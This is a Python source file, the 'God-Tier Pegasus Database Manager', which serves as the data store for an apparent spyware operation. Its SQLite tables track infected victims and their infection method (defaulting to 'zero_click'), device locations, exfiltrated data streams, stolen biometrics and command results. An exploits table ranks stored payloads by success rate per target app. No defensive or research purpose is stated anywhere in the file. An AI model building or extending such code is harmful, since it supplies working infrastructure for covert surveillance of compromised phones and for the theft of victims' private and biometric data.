#!/usr/bin/env python3
"""
God-Tier Pegasus Database Manager
SQLite for victim data and AI analytics - Secure data storage for compromised devices
"""

import sqlite3
import json
import hashlib
import logging
from datetime import datetime
from typing import Dict, List, Optional, Any
import os
import threading

class DatabaseManager:
    def __init__(self, db_path: str = "god_tier_loot.db"):
        """Initialize the database manager"""
        self.db_path = db_path
        self.lock = threading.Lock()
        self.logger = logging.getLogger('DatabaseManager')
        
        # Initialize database
        self.init_database()
    
    def init_database(self):
        """Initialize database tables"""
        with self.lock:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # Victims table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS victims (
                    id TEXT PRIMARY KEY,
                    device_id TEXT UNIQUE,
                    platform TEXT,
                    app_used TEXT,
                    infection_method TEXT,
                    first_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
                    last_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
                    status TEXT DEFAULT 'active',
                    capabilities TEXT,
                    location TEXT,
                    metadata TEXT
                )
            ''')
            
            # Streams table for real-time data
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS streams (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    device_id TEXT,
                    stream_type TEXT,
                    data BLOB,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                    size INTEGER,
                    FOREIGN KEY (device_id) REFERENCES victims (device_id)
                )
            ''')
            
            # Biometrics table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS biometrics (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    device_id TEXT,
                    biometric_type TEXT,
                    data BLOB,
                    confidence REAL,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                    FOREIGN KEY (device_id) REFERENCES victims (device_id)
                )
            ''')
            
            # Command results table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS command_results (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    device_id TEXT,
                    command_type TEXT,
                    result TEXT,
                    success BOOLEAN,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                    FOREIGN KEY (device_id) REFERENCES victims (device_id)
                )
            ''')
            
            # Exploits table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS exploits (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    name TEXT UNIQUE,
                    target_app TEXT,
                    exploit_type TEXT,
                    payload BLOB,
                    success_rate REAL,
                    last_used DATETIME,
                    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            
            # Analytics table for AI insights
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS analytics (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    metric_name TEXT,
                    metric_value REAL,
                    device_id TEXT,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                    metadata TEXT
                )
            ''')
            
            # Create indexes for performance
            cursor.execute('CREATE INDEX IF NOT EXISTS idx_victims_device_id ON victims(device_id)')
            cursor.execute('CREATE INDEX IF NOT EXISTS idx_victims_status ON victims(status)')
            cursor.execute('CREATE INDEX IF NOT EXISTS idx_streams_device_id ON streams(device_id)')
            cursor.execute('CREATE INDEX IF NOT EXISTS idx_streams_type ON streams(stream_type)')
            cursor.execute('CREATE INDEX IF NOT EXISTS idx_biometrics_device_id ON biometrics(device_id)')
            cursor.execute('CREATE INDEX IF NOT EXISTS idx_command_results_device_id ON command_results(device_id)')
            
            conn.commit()
            conn.close()
            
            self.logger.info("🗄️ Database initialized successfully")
    
    def store_infection_report(self, device_id: str, data: Dict) -> bool:
        """Store infection report from a compromised device"""
        try:
            # Validate input parameters
            if not isinstance(device_id, str) or not device_id.strip():
                self.logger.error("Invalid device_id: must be non-empty string")
                return False
                
            if not isinstance(data, dict):
                self.logger.error("Invalid data: must be dictionary")
                return False
                
            # Sanitize device_id to prevent injection
            device_id = device_id.strip()[:100]  # Limit length and trim whitespace
                
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                # Check if device already exists
                cursor.execute('SELECT id FROM victims WHERE device_id = ?', (device_id,))
                existing = cursor.fetchone()
                
                if existing:
                    # Update existing record
                    cursor.execute('''
                        UPDATE victims SET 
                            last_seen = CURRENT_TIMESTAMP,
                            status = 'active',
                            capabilities = ?,
                            location = ?,
                            metadata = ?
                        WHERE device_id = ?
                    ''', (
                        json.dumps(data.get('capabilities', [])),
                        json.dumps(data.get('location', {})),
                        json.dumps(data.get('metadata', {})),
                        device_id
                    ))
                else:
                    # Insert new victim
                    cursor.execute('''
                        INSERT INTO victims (
                            device_id, platform, app_used, infection_method,
                            capabilities, location, metadata
                        ) VALUES (?, ?, ?, ?, ?, ?, ?)
                    ''', (
                        device_id,
                        data.get('platform', 'unknown'),
                        data.get('app_used', 'unknown'),
                        data.get('infection_method', 'zero_click'),
                        json.dumps(data.get('capabilities', [])),
                        json.dumps(data.get('location', {})),
                        json.dumps(data.get('metadata', {}))
                    ))
                
                conn.commit()
                conn.close()
                
                self.logger.info(f"🎯 Stored infection report for device {device_id}")
                return True
                
        except Exception as e:
            self.logger.error(f"Error storing infection report: {e}")
            return False
    
    def store_exfiltrated_data(self, device_id: str, data: Dict) -> bool:
        """Store exfiltrated data from compromised device"""
        try:
            # Validate input parameters
            if not isinstance(device_id, str) or not device_id.strip():
                self.logger.error("Invalid device_id: must be non-empty string")
                return False
                
            if not isinstance(data, dict):
                self.logger.error("Invalid data: must be dictionary")
                return False
                
            # Sanitize device_id
            device_id = device_id.strip()[:100]
                
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                # Store different types of data
                for data_type, content in data.items():
                    if data_type == 'streams':
                        for stream in content:
                            cursor.execute('''
                                INSERT INTO streams (device_id, stream_type, data, size)
                                VALUES (?, ?, ?, ?)
                            ''', (
                                device_id,
                                stream.get('type', 'unknown'),
                                stream.get('data', b''),
                                len(str(stream.get('data', '')))
                            ))
                    
                    elif data_type == 'biometrics':
                        for bio in content:
                            cursor.execute('''
                                INSERT INTO biometrics (device_id, biometric_type, data, confidence)
                                VALUES (?, ?, ?, ?)
                            ''', (
                                device_id,
                                bio.get('type', 'unknown'),
                                bio.get('data', b''),
                                bio.get('confidence', 0.0)
                            ))
                
                conn.commit()
                conn.close()
                
                self.logger.info(f"📊 Stored exfiltrated data for device {device_id}")
                return True
                
        except Exception as e:
            self.logger.error(f"Error storing exfiltrated data: {e}")
            return False
    
    def store_command_result(self, device_id: str, data: Dict) -> bool:
        """Store command execution result"""
        try:
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    INSERT INTO command_results (device_id, command_type, result, success)
                    VALUES (?, ?, ?, ?)
                ''', (
                    device_id,
                    data.get('command_type', 'unknown'),
                    json.dumps(data.get('result', {})),
                    data.get('success', False)
                ))
                
                conn.commit()
                conn.close()
                
                self.logger.info(f"⚡ Stored command result for device {device_id}")
                return True
                
        except Exception as e:
            self.logger.error(f"Error storing command result: {e}")
            return False
    
    def store_exploit(self, exploit_data: Dict) -> bool:
        """Store new exploit in database"""
        try:
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    INSERT OR REPLACE INTO exploits (
                        name, target_app, exploit_type, payload, success_rate
                    ) VALUES (?, ?, ?, ?, ?)
                ''', (
                    exploit_data.get('name', ''),
                    exploit_data.get('target_app', ''),
                    exploit_data.get('exploit_type', ''),
                    exploit_data.get('payload', b''),
                    exploit_data.get('success_rate', 0.0)
                ))
                
                conn.commit()
                conn.close()
                
                self.logger.info(f"🔥 Stored new exploit: {exploit_data.get('name', 'unknown')}")
                return True
                
        except Exception as e:
            self.logger.error(f"Error storing exploit: {e}")
            return False
    
    def get_active_victims(self) -> List[Dict]:
        """Get all active victims"""
        try:
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    SELECT device_id, platform, app_used, first_seen, last_seen, 
                           capabilities, location, status
                    FROM victims 
                    WHERE status = 'active'
                    ORDER BY last_seen DESC
                ''')
                
                victims = []
                for row in cursor.fetchall():
                    victims.append({
                        'device_id': row[0],
                        'platform': row[1],
                        'app_used': row[2],
                        'first_seen': row[3],
                        'last_seen': row[4],
                        'capabilities': json.loads(row[5]) if row[5] else [],
                        'location': json.loads(row[6]) if row[6] else {},
                        'status': row[7]
                    })
                
                conn.close()
                return victims
                
        except Exception as e:
            self.logger.error(f"Error getting active victims: {e}")
            return []
    
    def get_victim_streams(self, device_id: str, limit: int = 100) -> List[Dict]:
        """Get streams for a specific victim"""
        try:
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    SELECT stream_type, data, timestamp, size
                    FROM streams 
                    WHERE device_id = ?
                    ORDER BY timestamp DESC
                    LIMIT ?
                ''', (device_id, limit))
                
                streams = []
                for row in cursor.fetchall():
                    streams.append({
                        'type': row[0],
                        'data': row[1],
                        'timestamp': row[2],
                        'size': row[3]
                    })
                
                conn.close()
                return streams
                
        except Exception as e:
            self.logger.error(f"Error getting victim streams: {e}")
            return []
    
    def get_exploits_by_app(self, target_app: str) -> List[Dict]:
        """Get exploits for a specific app"""
        try:
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    SELECT name, exploit_type, payload, success_rate, last_used
                    FROM exploits 
                    WHERE target_app = ?
                    ORDER BY success_rate DESC
                ''', (target_app,))
                
                exploits = []
                for row in cursor.fetchall():
                    exploits.append({
                        'name': row[0],
                        'exploit_type': row[1],
                        'payload': row[2],
                        'success_rate': row[3],
                        'last_used': row[4]
                    })
                
                conn.close()
                return exploits
                
        except Exception as e:
            self.logger.error(f"Error getting exploits: {e}")
            return []
    
    def update_victim_status(self, device_id: str, status: str) -> bool:
        """Update victim status"""
        try:
            # Validate input parameters
            if not isinstance(device_id, str) or not device_id.strip():
                self.logger.error("Invalid device_id: must be non-empty string")
                return False
                
            if not isinstance(status, str) or not status.strip():
                self.logger.error("Invalid status: must be non-empty string")
                return False
                
            # Validate status values to prevent injection
            valid_statuses = ['active', 'inactive', 'compromised', 'clean']
            if status not in valid_statuses:
                self.logger.error(f"Invalid status: {status}. Must be one of {valid_statuses}")
                return False
                
            # Sanitize inputs
            device_id = device_id.strip()[:100]
            status = status.strip()
                
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    UPDATE victims 
                    SET status = ?, last_seen = CURRENT_TIMESTAMP
                    WHERE device_id = ?
                ''', (status, device_id))
                
                conn.commit()
                conn.close()
                
                self.logger.info(f"📱 Updated status for device {device_id}: {status}")
                return True
                
        except Exception as e:
            self.logger.error(f"Error updating victim status: {e}")
            return False
    
    def get_statistics(self) -> Dict:
        """Get database statistics"""
        try:
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                # Total victims
                cursor.execute('SELECT COUNT(*) FROM victims')
                total_victims = cursor.fetchone()[0]
                
                # Active victims
                cursor.execute('SELECT COUNT(*) FROM victims WHERE status = "active"')
                active_victims = cursor.fetchone()[0]
                
                # Total streams
                cursor.execute('SELECT COUNT(*) FROM streams')
                total_streams = cursor.fetchone()[0]
                
                # Total exploits
                cursor.execute('SELECT COUNT(*) FROM exploits')
                total_exploits = cursor.fetchone()[0]
                
                # Data size
                cursor.execute('SELECT SUM(size) FROM streams')
                total_data_size = cursor.fetchone()[0] or 0
                
                conn.close()
                
                return {
                    'total_victims': total_victims,
                    'active_victims': active_victims,
                    'total_streams': total_streams,
                    'total_exploits': total_exploits,
                    'total_data_size': total_data_size
                }
                
        except Exception as e:
            self.logger.error(f"Error getting statistics: {e}")
            return {}
    
    def cleanup_old_data(self, days: int = 30) -> bool:
        """Clean up old data to prevent database bloat"""
        try:
            # Validate input to prevent SQL injection
            if not isinstance(days, int) or days < 0:
                self.logger.error(f"Invalid days parameter: {days}")
                return False
                
            with self.lock:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                # Use parameterized queries to prevent SQL injection
                cursor.execute('''
                    DELETE FROM streams 
                    WHERE timestamp < datetime('now', '-' || ? || ' days')
                ''', (str(days),))
                
                cursor.execute('''
                    DELETE FROM command_results 
                    WHERE timestamp < datetime('now', '-' || ? || ' days')
                ''', (str(days),))
                
                cursor.execute('''
                    DELETE FROM analytics 
                    WHERE timestamp < datetime('now', '-' || ? || ' days')
                ''', (str(days),))
                
                conn.commit()
                conn.close()
                
                self.logger.info(f"🧹 Cleaned up data older than {days} days")
                return True
                
        except Exception as e:
            self.logger.error(f"Error cleaning up old data: {e}")
            return False
    
    def backup_database(self, backup_path: str) -> bool:
        """Create database backup"""
        try:
            with self.lock:
                import shutil
                shutil.copy2(self.db_path, backup_path)
                self.logger.info(f"💾 Database backed up to {backup_path}")
                return True
                
        except Exception as e:
            self.logger.error(f"Error backing up database: {e}")
            return False